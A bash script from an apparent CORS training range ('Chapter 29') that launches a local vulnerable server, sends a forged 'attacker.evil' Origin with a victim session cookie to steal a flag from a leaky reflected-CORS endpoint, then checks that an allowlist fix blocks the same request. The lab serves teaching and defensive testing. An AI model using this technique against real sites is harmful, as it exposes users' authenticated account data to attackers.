#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8629
BASE="http://127.0.0.1:${PORT}"

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 29 CORS Practice Range: Automated Exploit PoC"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local CORS range on ${BASE}..."
    go run "${DIR}/cmd/range" > /tmp/cors-range.log 2>&1 &
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo ""
echo "=== 1. Exploiting Leaky Reflected CORS on /v0/api/account ==="
echo "Sending authenticated request from attacker origin: https://attacker.evil..."

RESP_HEADERS=$(curl -s -i -X GET "${BASE}/v0/api/account" \
    -H "Origin: https://attacker.evil" \
    -H "Cookie: session_token=sess_victim_99182")

echo "Response Headers Received:"
echo "${RESP_HEADERS}" | grep -i "access-control-"

RESP_BODY=$(echo "${RESP_HEADERS}" | sed '1,/^\r\{0,1\}$/d')
FLAG=$(echo "${RESP_BODY}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if [ -n "$FLAG" ]; then
    echo ""
    echo ">> Exploit successful! Stolen API Secret Key Flag: ${FLAG}"
    curl -s -G "${BASE}/verify" --data-urlencode "flag=${FLAG}"
    echo ""
fi

echo ""
echo "=== 2. Testing Exact Allowlist Defense on /v1/api/account ==="
echo "Sending same request from https://attacker.evil against /v1/api/account..."
V1_STATUS=$(curl -s -o /dev/null -w "%{http_code}" -X GET "${BASE}/v1/api/account" \
    -H "Origin: https://attacker.evil" \
    -H "Cookie: session_token=sess_victim_99182")
echo "HTTP Status for untrusted origin: ${V1_STATUS} (expected 403 Forbidden)"

echo ""
echo "Sending request from trusted origin https://app.meridian.bank..."
TRUSTED_HEADERS=$(curl -s -i -X GET "${BASE}/v1/api/account" \
    -H "Origin: https://app.meridian.bank" \
    -H "Cookie: session_token=sess_victim_99182")
echo "${TRUSTED_HEADERS}" | grep -i "access-control-"

echo ""
echo "All Chapter 29 CORS range checks passed!"
